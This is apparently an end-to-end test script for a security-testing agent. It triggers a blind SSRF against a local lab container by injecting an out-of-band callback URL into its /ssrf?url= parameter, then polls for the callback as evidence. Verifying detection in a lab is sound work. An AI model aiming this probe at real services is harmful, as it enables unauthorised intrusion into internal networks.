"""P6-03 盲 SSRF 回连 runner（在 aias-ai 容器内执行）。

链路：oob_probe 分配 token → 把 OOB URL 注入靶场 /ssrf?url= → 靶场服务端真的去 fetch
（响应一律 {"ok":true} 不回显，所以是"盲"）→ OOB 收到回连 → oob_poll 写 task_evidence。

用法（由 scripts/e2e/verify_p6_ssrf.py 调用）：
    docker exec -w /app -e PYTHONPATH=/app -e ALLOW_INTERNAL_TARGETS=1 aias-ai \
        python scripts/e2e/_oob_ssrf_runner.py --task-id <uuid> --lab http://lab-l1:18100
退出码 0 = 命中且证据落库。
"""
from __future__ import annotations

import argparse
import asyncio
import json
import os
import sys

import httpx

from app.agent.oob_tools import _oob_poll, _oob_probe


async def main(task_id: str, lab: str, wait: int) -> int:
    probe = await _oob_probe({"kind": "both", "note": "blind ssrf on /ssrf?url="}, 0, task_id)
    if not probe.get("ok"):
        print(json.dumps({"error": "probe_failed", "detail": probe}, ensure_ascii=False))
        return 2
    url = probe["templates"]["http"]
    token = probe["token"]

    ssrf_status = 0
    ssrf_body = ""
    try:
        async with httpx.AsyncClient(timeout=20, trust_env=False) as client:
            resp = await client.get(f"{lab}/ssrf", params={"url": url})
            ssrf_status = resp.status_code
            ssrf_body = resp.text[:200]
    except Exception as exc:  # noqa: BLE001 靶场不可达要显式报出来
        ssrf_body = f"{type(exc).__name__}: {exc}"

    poll = await _oob_poll({"token": token, "timeout": wait}, 0, task_id)
    out = {
        "task_id": task_id,
        "token": token,
        "oob_url": url,
        "ssrf": {"status": ssrf_status, "body": ssrf_body},
        "poll": poll,
    }
    print(json.dumps(out, ensure_ascii=False))
    return 0 if poll.get("hit") and poll.get("evidence_ids") else 1


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--task-id", required=True)
    parser.add_argument("--lab", default=os.getenv("LAB_URL", "http://lab-l1:18100"))
    parser.add_argument("--wait", type=int, default=20)
    args = parser.parse_args()
    sys.exit(asyncio.run(main(args.task_id, args.lab.rstrip("/"), args.wait)))
